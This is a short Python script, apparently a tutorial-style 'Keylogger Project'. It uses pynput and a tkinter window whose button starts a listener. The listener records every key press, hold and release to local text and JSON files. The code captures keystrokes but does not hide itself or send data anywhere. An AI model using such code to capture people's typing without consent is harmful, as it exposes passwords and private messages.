import tkinter as tk
from tkinter import *
from pynput import keyboard
import json

# --- Global Variables ---
key_list = []
x = False
key_strokes = ""

# --- File Operations ---
def update_txt_file(key):
    # 'w+' creates the file or overwrites it with the updated string
    with open('logs.txt', 'w+') as key_stroke:
        key_stroke.write(key)

def update_json_file(key_list):
    # 'wb' writes the data in binary format
    with open('logs.json', 'wb') as key_log:
        key_list_bytes = json.dumps(key_list).encode()
        key_log.write(key_list_bytes)

# --- Keyboard Event Handlers ---
def on_press(key):
    global x, key_list
    if x == False:
        key_list.append({'Pressed': f'{key}'})
        x = True
    if x == True:
        # Records if a key is being held down
        key_list.append({'Held': f'{key}'})
    update_json_file(key_list)

def on_release(key):
    global x, key_list, key_strokes
    key_list.append({'Released': f'{key}'})
    if x == True:
        x = False
    update_json_file(key_list)
    
    # Builds the readable string for the text file
    key_strokes = key_strokes + str(key)
    update_txt_file(str(key_strokes))

# --- Graphical User Interface (GUI) ---
root = tk.Tk()
root.geometry("250x300")
root.title("Keylogger Page")
root.configure(bg='blue')

# Label and Button as seen in the video session
label = tk.Label(root, text="Keylogger Project", font=("Arial", 12, "bold"), bg='white')
label.pack(pady=20)

# The listener is defined here but starts when the button is clicked
listener = keyboard.Listener(on_press=on_press, on_release=on_release)

def start_logger():
    listener.start()
    label.config(text="Keylogger is running...", fg="green")

btn = tk.Button(root, text="Start Keylogger", command=start_logger, width=15)
btn.pack(pady=20)

root.mainloop()